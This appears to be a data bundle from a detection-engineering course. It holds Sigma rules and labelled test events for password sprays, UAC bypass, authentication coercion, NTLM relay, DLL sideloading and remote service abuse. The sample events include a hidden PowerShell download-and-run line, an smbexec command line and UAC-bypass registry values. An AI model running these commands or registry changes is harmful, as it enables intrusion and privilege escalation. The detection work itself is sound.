`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`counting-distinct-accounts`,text:`Counting distinct accounts`},title:`Failed network logon`,rule:`title: Failed network logon
id: 3d9b1f62-7a4c-4e58-b0d3-5c6e7f8a9b10
name: failed_network_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  filter_main_local:
    - IpAddress: '-'
    - IpAddress|cidr:
        - '127.0.0.0/8'
        - '::1/128'
  condition: selection and not filter_main_local
level: informational
---
title: Password spray from one source
name: password_spray_from_one_source
correlation:
  type: value_count
  rules:
    - failed_network_logon
  group-by:
    - IpAddress
  timespan: 30m
  condition:
    field: TargetUserName
    gte: 10
level: high
`,pipelines:[],filters:[`title: Vulnerability scanner logon failures
logsource:
  product: windows
  service: security
filter:
  rules:
    - 3d9b1f62-7a4c-4e58-b0d3-5c6e7f8a9b10 # Failed network logon
  selection:
    IpAddress|cidr: '192.0.2.10/32'
    TargetUserName: 'svc_vulnscan'
  condition: not selection
`],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "A remote address tries alice with a wrong password", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5", "SubStatus": "0xc000006a"},
  {"_expect": true, "_note": "The same address tries bob, an account name that does not exist", "EventID": 4625, "LogonType": 3, "TargetUserName": "bob", "IpAddress": "203.0.113.5", "SubStatus": "0xc0000064"},
  {"_expect": false, "_note": "Carol mistypes her password at the console of her own machine", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1", "SubStatus": "0xc000006a"},
  {"_expect": false, "_note": "A service fails to start as svc_backup with a bad password", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-", "SubStatus": "0xc000006a"},
  {"_expect": false, "_note": "A local process fails a network logon as dave over IPv6 loopback", "EventID": 4625, "LogonType": 3, "TargetUserName": "dave", "IpAddress": "::1", "SubStatus": "0xc000006a"},
  {"_expect": false, "_note": "The vulnerability scanner fails to log on with its own service account", "EventID": 4625, "LogonType": 3, "TargetUserName": "svc_vulnscan", "IpAddress": "192.0.2.10", "SubStatus": "0xc000006a"},
  {"_expect": true, "_note": "The scanner host fails a network logon as erin, an ordinary user", "EventID": 4625, "LogonType": 3, "TargetUserName": "erin", "IpAddress": "192.0.2.10", "SubStatus": "0xc000006a"}
]
`,replay:`[
  {"note": "One address tries ten accounts, one a minute", "alert": true, "every": "1m", "events": [
    {"_times": 10, "EventID": 4625, "LogonType": 3, "TargetUserName": "user{n}", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "A phone with an old password fails as alice forty times", "alert": false, "every": "30s", "events": [
    {"_times": 40, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "198.51.100.23"}
  ]},
  {"note": "One address tries an account every ten minutes for three hours", "alert": false, "every": "10m", "events": [
    {"_times": 18, "EventID": 4625, "LogonType": 3, "TargetUserName": "user{n}", "IpAddress": "203.0.113.5"}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`ssh-sprays-on-linux`,text:`SSH sprays on Linux`},title:`Failed SSH logon`,rule:`title: Failed SSH logon
id: 2f8c6a05-b7d3-4e19-a640-9c1e5d8b3f72
name: failed_ssh_logon
logsource:
  product: linux
  service: sshd
detection:
  selection:
    message|contains:
      - 'Failed password for '
      - 'PAM: Authentication failure for '
      - 'Invalid user '
      - ' authenticating user '
  condition: selection
level: informational
---
title: SSH password spray from one source
name: ssh_spray_from_one_source
correlation:
  type: value_count
  rules:
    - failed_ssh_logon
  group-by:
    - src_ip
  timespan: 30m
  condition:
    field: user
    gte: 5
level: high
`,pipelines:[],filters:[`title: Vulnerability scanner SSH failures
logsource:
  product: linux
  service: sshd
filter:
  rules:
    - 2f8c6a05-b7d3-4e19-a640-9c1e5d8b3f72 # Failed SSH logon
  selection:
    src_ip: '192.0.2.10'
    user: 'svc_vulnscan'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`sqlite`],events:`[
  {"_expect": true, "_note": "The spray tries root", "message": "Failed password for root from 203.0.113.9 port 40112 ssh2", "user": "root", "src_ip": "203.0.113.9", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "A guess at a keyboard-interactive prompt", "message": "PAM: Authentication failure for backup from 203.0.113.9", "user": "backup", "src_ip": "203.0.113.9", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The spray tries an account that doesn't exist", "message": "Invalid user admin from 203.0.113.9 port 40114", "user": "admin", "src_ip": "203.0.113.9", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The spray reaches a key-only server", "message": "Connection closed by authenticating user root 203.0.113.9 port 40116 [preauth]", "user": "root", "src_ip": "203.0.113.9", "host": "db01.contoso.com"},
  {"_expect": false, "_note": "An engineer logs in with a key", "message": "Accepted publickey for jdoe from 192.0.2.44 port 51022 ssh2: ED25519 SHA256:example", "user": "jdoe", "src_ip": "192.0.2.44", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "The vulnerability scanner checks SSH logins", "message": "Failed password for invalid user svc_vulnscan from 192.0.2.10 port 39914 ssh2", "user": "svc_vulnscan", "src_ip": "192.0.2.10", "host": "web01.contoso.com"}
]
`,replay:`[
  {"note": "One address tries five accounts in eight seconds", "alert": true, "every": "2s", "events": [
    {"_times": 5, "message": "Invalid user user{n} from 203.0.113.9 port 40114", "user": "user{n}", "src_ip": "203.0.113.9", "host": "web01.contoso.com"}
  ]},
  {"note": "One address tries root two hundred times", "alert": false, "every": "2s", "events": [
    {"_times": 200, "message": "Invalid user root from 203.0.113.9 port 40114", "user": "root", "src_ip": "203.0.113.9", "host": "web01.contoso.com"}
  ]}
]
`}],"deeper/uac-bypass":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`ms-settings protocol handler hijack`,rule:`title: ms-settings protocol handler hijack
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\ms-settings\\shell\\open\\command'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator sets the payload as the ms-settings open command", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An operator adds the empty DelegateExecute value", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\shell\\\\open\\\\command\\\\DelegateExecute", "Details": "(Empty)"},
  {"_expect": true, "_note": "An operator points ms-settings at a made-up ProgID through CurVer", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\CurVer\\\\(Default)", "Details": ".contoso"},
  {"_expect": false, "_note": "The same operator stores the payload under the made-up ProgID", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\.contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": false, "_note": "The Notepad++ installer registers its own open command", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\npp.8.7.Installer.x64.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\Notepad++_file\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Program Files\\\\Notepad++\\\\notepad++.exe\\" \\"%1\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`ms-settings protocol handler hijack`,rule:`title: ms-settings protocol handler hijack
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains:
      - '\\ms-settings\\shell\\open\\command'
      - '\\ms-settings\\CurVer'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator sets the payload as the ms-settings open command", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An operator adds the empty DelegateExecute value", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\shell\\\\open\\\\command\\\\DelegateExecute", "Details": "(Empty)"},
  {"_expect": true, "_note": "An operator points ms-settings at a made-up ProgID through CurVer", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\ms-settings\\\\CurVer\\\\(Default)", "Details": ".contoso"},
  {"_expect": false, "_note": "The same operator stores the payload under the made-up ProgID", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\\\.contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": false, "_note": "The Notepad++ installer registers its own open command", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\npp.8.7.Installer.x64.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\Notepad++_file\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Program Files\\\\Notepad++\\\\notepad++.exe\\" \\"%1\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-elevated-child`,text:`The elevated child`},title:`Child of an auto-elevating settings binary`,rule:`title: Child of an auto-elevating settings binary
id: 2a7d9c35-1f6e-4b82-8c40-6e3b5a1d9f27
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\\fodhelper.exe'
      - '\\ComputerDefaults.exe'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Windows Error Reporting for settings binaries
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2a7d9c35-1f6e-4b82-8c40-6e3b5a1d9f27 # Child of an auto-elevating settings binary
  selection:
    Image: 'C:\\Windows\\System32\\WerFault.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "fodhelper starts the operator's payload at high integrity", "ParentImage": "C:\\\\Windows\\\\System32\\\\fodhelper.exe", "Image": "C:\\\\Users\\\\Public\\\\p.exe", "CommandLine": "C:\\\\Users\\\\Public\\\\p.exe", "IntegrityLevel": "High", "User": "CONTOSO\\\\alice"},
  {"_expect": true, "_note": "ComputerDefaults starts PowerShell through the CurVer ProgID", "ParentImage": "C:\\\\Windows\\\\System32\\\\ComputerDefaults.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -c iex(iwr http://203.0.113.7/s.ps1)", "IntegrityLevel": "High", "User": "CONTOSO\\\\alice"},
  {"_expect": false, "_note": "Windows Error Reporting collects a crash of fodhelper", "ParentImage": "C:\\\\Windows\\\\System32\\\\fodhelper.exe", "Image": "C:\\\\Windows\\\\System32\\\\WerFault.exe", "CommandLine": "C:\\\\Windows\\\\System32\\\\WerFault.exe -u -p 7412 -s 1188", "IntegrityLevel": "High", "User": "CONTOSO\\\\alice"},
  {"_expect": false, "_note": "A user opens Optional features from Settings", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\fodhelper.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\fodhelper.exe\\"", "IntegrityLevel": "High", "User": "CONTOSO\\\\alice"},
  {"_expect": true, "_note": "An operator names their payload WerFault.exe in a user folder", "ParentImage": "C:\\\\Windows\\\\System32\\\\fodhelper.exe", "Image": "C:\\\\Users\\\\Public\\\\WerFault.exe", "CommandLine": "C:\\\\Users\\\\Public\\\\WerFault.exe -u -p 7412 -s 1188", "IntegrityLevel": "High", "User": "CONTOSO\\\\alice"}
]
`}],"deeper/coercion":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`PetitPotam anonymous pipe access`,rule:`title: PetitPotam anonymous pipe access
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName|endswith: '\\IPC$'
    RelativeTargetName: lsarpc
    SubjectUserName: ANONYMOUS LOGON
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Unpatched DC01 receives PetitPotam over an anonymous lsarpc bind", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "lsarpc", "AccessMask": "0x3"},
  {"_expect": true, "_note": "PetitPotam with a phished user's password over the efsrpc pipe", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "efsrpc", "AccessMask": "0x3"},
  {"_expect": true, "_note": "DFSCoerce against DC02 with the same user", "EventID": 5145, "Computer": "DC02.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "netdfs", "AccessMask": "0x3"},
  {"_expect": true, "_note": "PrinterBug through the print spooler on DC02", "EventID": 5145, "Computer": "DC02.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "spoolss", "AccessMask": "0x3"},
  {"_expect": false, "_note": "A workstation looks up a SID through LSA, as every domain member does", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "WKS042$", "SubjectDomainName": "CONTOSO", "IpAddress": "192.0.2.42", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "lsarpc", "AccessMask": "0x3"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Authentication coercion pipe opened`,rule:`title: Authentication coercion pipe opened
id: 01d21938-31e9-4929-a70f-a09b3c940259
logsource:
  product: windows
  service: security
detection:
  selection_pipes:
    EventID: 5145
    ShareName|endswith: '\\IPC$'
    RelativeTargetName:
      - efsrpc
      - netdfs
      - spoolss
      - Fssagentrpc
  selection_anonymous:
    EventID: 5145
    ShareName|endswith: '\\IPC$'
    RelativeTargetName: lsarpc
    SubjectUserName: ANONYMOUS LOGON
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[`title: Admin hosts that manage DFS and printers
logsource:
  product: windows
  service: security
filter:
  rules:
    - 01d21938-31e9-4929-a70f-a09b3c940259 # Authentication coercion pipe opened
  jump_hosts:
    IpAddress:
      - 192.0.2.10
      - 192.0.2.11
  condition: not jump_hosts
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Unpatched DC01 receives PetitPotam over an anonymous lsarpc bind", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "lsarpc", "AccessMask": "0x3"},
  {"_expect": true, "_note": "PetitPotam with a phished user's password over the efsrpc pipe", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "efsrpc", "AccessMask": "0x3"},
  {"_expect": true, "_note": "DFSCoerce against DC02 with the same user", "EventID": 5145, "Computer": "DC02.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "netdfs", "AccessMask": "0x3"},
  {"_expect": true, "_note": "PrinterBug through the print spooler on DC02", "EventID": 5145, "Computer": "DC02.contoso.com", "SubjectUserName": "jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "spoolss", "AccessMask": "0x3"},
  {"_expect": false, "_note": "A workstation looks up a SID through LSA, as every domain member does", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "WKS042$", "SubjectDomainName": "CONTOSO", "IpAddress": "192.0.2.42", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "lsarpc", "AccessMask": "0x3"},
  {"_expect": false, "_note": "An admin edits a DFS namespace from the jump host", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "192.0.2.10", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "netdfs", "AccessMask": "0x3"},
  {"_expect": true, "_note": "The same admin account calls DFS from a workstation it doesn't belong on", "EventID": 5145, "Computer": "DC01.contoso.com", "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "IpAddress": "198.51.100.23", "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "netdfs", "AccessMask": "0x3"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-relayed-logon-on-ad-cs`,text:`The relayed logon on AD CS`},title:`Domain controller account logs on with NTLM`,rule:`title: Domain controller account logs on with NTLM
id: 09d6f4ec-bfd0-435a-963e-fec608f26d17
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 3
    AuthenticationPackageName: NTLM
    TargetUserName:
      - DC01$
      - DC02$
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The CA's IIS logs DC01$ relayed from the attacker's host", "EventID": 4624, "Computer": "CA01.contoso.com", "TargetUserName": "DC01$", "TargetDomainName": "CONTOSO", "LogonType": 3, "AuthenticationPackageName": "NTLM", "LmPackageName": "NTLM V2", "IpAddress": "198.51.100.23", "WorkstationName": "DC01"},
  {"_expect": false, "_note": "DC01 reads a share on the CA with Kerberos", "EventID": 4624, "Computer": "CA01.contoso.com", "TargetUserName": "DC01$", "TargetDomainName": "CONTOSO", "LogonType": 3, "AuthenticationPackageName": "Kerberos", "LmPackageName": "-", "IpAddress": "192.0.2.5", "WorkstationName": "-"},
  {"_expect": false, "_note": "A user enrols for a certificate through web enrollment with NTLM", "EventID": 4624, "Computer": "CA01.contoso.com", "TargetUserName": "jdoe", "TargetDomainName": "CONTOSO", "LogonType": 3, "AuthenticationPackageName": "NTLM", "LmPackageName": "NTLM V2", "IpAddress": "192.0.2.42", "WorkstationName": "WKS042"}
]
`}],"deeper/dll-sideloading":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Sideloaded system DLL by name`,rule:`title: Sideloaded system DLL by name
logsource:
  product: windows
  category: image_load
detection:
  selection:
    ImageLoaded|endswith:
      - '\\msimg32.dll'
      - '\\version.dll'
      - '\\WindowsCodecs.dll'
      - '\\dbghelp.dll'
  filter_system:
    ImageLoaded|startswith:
      - 'C:\\Windows\\System32\\'
      - 'C:\\Windows\\SysWOW64\\'
      - 'C:\\Windows\\WinSxS\\'
  condition: selection and not filter_system
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A staged consent.exe loads msimg32.dll from its own temp folder", "EventID": 7, "Image": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\opm\\\\consent.exe", "ImageLoaded": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\opm\\\\msimg32.dll", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": false, "_note": "Explorer loads the real msimg32.dll", "EventID": 7, "Image": "C:\\\\Windows\\\\explorer.exe", "ImageLoaded": "C:\\\\Windows\\\\System32\\\\msimg32.dll", "Signed": "true", "Signature": "Microsoft Windows", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "The Canon tool in AppData loads the CANONSTAGER loader", "EventID": 7, "Image": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Roaming\\\\cnmpaui.exe", "ImageLoaded": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Roaming\\\\cnmpaui.dll", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": false, "_note": "A vendor viewer loads the signed copy of version.dll it ships with", "EventID": 7, "Image": "C:\\\\Program Files\\\\Contoso\\\\Viewer\\\\viewer.exe", "ImageLoaded": "C:\\\\Program Files\\\\Contoso\\\\Viewer\\\\version.dll", "Signed": "true", "Signature": "Contoso Ltd", "SignatureStatus": "Valid"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Unsigned DLL loaded by a process in a user-writable folder`,rule:`title: Unsigned DLL loaded by a process in a user-writable folder
id: 8d2f4c1a-6b3e-4f7a-9c5d-2e1b0a7f6c93
logsource:
  product: windows
  category: image_load
detection:
  selection_process:
    Image|contains:
      - '\\AppData\\'
      - '\\ProgramData\\'
      - '\\Users\\Public\\'
      - '\\Windows\\Temp\\'
      - '\\PerfLogs\\'
  selection_dll:
    ImageLoaded|contains:
      - '\\AppData\\'
      - '\\ProgramData\\'
      - '\\Users\\Public\\'
      - '\\Windows\\Temp\\'
      - '\\PerfLogs\\'
    Signed: 'false'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[`title: Per-user and in-house software that loads unsigned DLLs
logsource:
  product: windows
  category: image_load
filter:
  rules:
    - 8d2f4c1a-6b3e-4f7a-9c5d-2e1b0a7f6c93 # Unsigned DLL loaded by a process in a user-writable folder
  python_user_install:
    Image|endswith: '\\AppData\\Local\\Programs\\Python\\Python312\\python.exe'
    ImageLoaded|contains: '\\AppData\\Local\\Programs\\Python\\Python312\\Lib\\site-packages\\'
  contoso_inventory:
    Image: 'C:\\ProgramData\\Contoso\\Inventory\\inventory.exe'
    ImageLoaded|startswith: 'C:\\Windows\\Temp\\_MEI'
  condition: not (python_user_install or contoso_inventory)
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A staged consent.exe loads msimg32.dll from its own temp folder", "EventID": 7, "Image": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\opm\\\\consent.exe", "ImageLoaded": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Temp\\\\opm\\\\msimg32.dll", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": false, "_note": "Explorer loads the real msimg32.dll", "EventID": 7, "Image": "C:\\\\Windows\\\\explorer.exe", "ImageLoaded": "C:\\\\Windows\\\\System32\\\\msimg32.dll", "Signed": "true", "Signature": "Microsoft Windows", "SignatureStatus": "Valid"},
  {"_expect": true, "_note": "The Canon tool in AppData loads the CANONSTAGER loader", "EventID": 7, "Image": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Roaming\\\\cnmpaui.exe", "ImageLoaded": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Roaming\\\\cnmpaui.dll", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": false, "_note": "A vendor viewer loads the signed copy of version.dll it ships with", "EventID": 7, "Image": "C:\\\\Program Files\\\\Contoso\\\\Viewer\\\\viewer.exe", "ImageLoaded": "C:\\\\Program Files\\\\Contoso\\\\Viewer\\\\version.dll", "Signed": "true", "Signature": "Contoso Ltd", "SignatureStatus": "Valid"},
  {"_expect": false, "_note": "A per-user Python install loads an unsigned extension module", "EventID": 7, "Image": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Programs\\\\Python\\\\Python312\\\\python.exe", "ImageLoaded": "C:\\\\Users\\\\jdoe\\\\AppData\\\\Local\\\\Programs\\\\Python\\\\Python312\\\\Lib\\\\site-packages\\\\yaml\\\\_yaml.cp312-win_amd64.pyd", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": false, "_note": "The in-house inventory agent, built with PyInstaller, unpacks to Windows\\\\Temp as SYSTEM", "EventID": 7, "Image": "C:\\\\ProgramData\\\\Contoso\\\\Inventory\\\\inventory.exe", "ImageLoaded": "C:\\\\Windows\\\\Temp\\\\_MEI41822\\\\python312.dll", "Signed": "false", "SignatureStatus": "Unavailable"},
  {"_expect": true, "_note": "An attacker drops python.exe into Users\\\\Public beside their own DLL", "EventID": 7, "Image": "C:\\\\Users\\\\Public\\\\Libraries\\\\python.exe", "ImageLoaded": "C:\\\\Users\\\\Public\\\\Libraries\\\\python312.dll", "Signed": "false", "SignatureStatus": "Unavailable"}
]
`}],"deeper/remote-services":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Remote service runs a shell`,rule:`title: Remote service runs a shell
logsource:
  product: windows
  service: system
detection:
  selection_eid:
    Provider_Name: 'Service Control Manager'
    EventID: 7045
  selection_tool:
    - ServiceName: 'PSEXESVC'
    - ImagePath|contains:
        - 'cmd.exe /c'
        - 'powershell'
  condition: selection_eid and selection_tool
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An administrator runs Sysinternals PsExec against a server", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\\\PSEXESVC.exe", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker runs Impacket smbexec, which puts the command in the service", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "pLwKcVxe", "ImagePath": "%COMSPEC% /Q /c echo whoami ^> \\\\\\\\%COMPUTERNAME%\\\\C$\\\\__output_RtYbNmQa 2^>^&1 > %SYSTEMROOT%\\\\hGfDsAzx.bat & %COMSPEC% /Q /c %SYSTEMROOT%\\\\hGfDsAzx.bat & del %SYSTEMROOT%\\\\hGfDsAzx.bat", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker runs Impacket psexec, which uploads a randomly named binary to ADMIN$", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "kQzr", "ImagePath": "%systemroot%\\\\XbTgQhLe.exe", "AccountName": "LocalSystem"},
  {"_expect": true, "_note": "An attacker installs a Cobalt Strike service payload that runs from the loopback ADMIN$ share", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "a1b2c3d", "ImagePath": "\\\\\\\\127.0.0.1\\\\ADMIN$\\\\a1b2c3d.exe", "AccountName": "LocalSystem"},
  {"_expect": false, "_note": "Windows Update installs a kernel driver", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "vmci", "ImagePath": "\\\\SystemRoot\\\\System32\\\\drivers\\\\vmci.sys", "AccountName": ""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-image-path`,text:`Matching the image path`},title:`Remote service runs a shell or an ADMIN$ binary`,rule:`title: Remote service runs a shell or an ADMIN$ binary
id: 6d2e8f14-3b7a-4c59-a0e1-9f4c2b7d8e36
logsource:
  product: windows
  service: system
detection:
  selection_eid:
    Provider_Name: 'Service Control Manager'
    EventID: 7045
  selection_shell:
    ImagePath|contains:
      - '%COMSPEC%'
      - 'cmd.exe'
      - 'cmd /'
      - 'powershell'
      - 'pwsh'
  selection_windir:
    ImagePath|contains:
      - '%SystemRoot%\\'
      - ':\\Windows\\'
      - '\\ADMIN$\\'
  filter_main_os:
    ImagePath|contains:
      - '\\System32\\'
      - '\\SysWOW64\\'
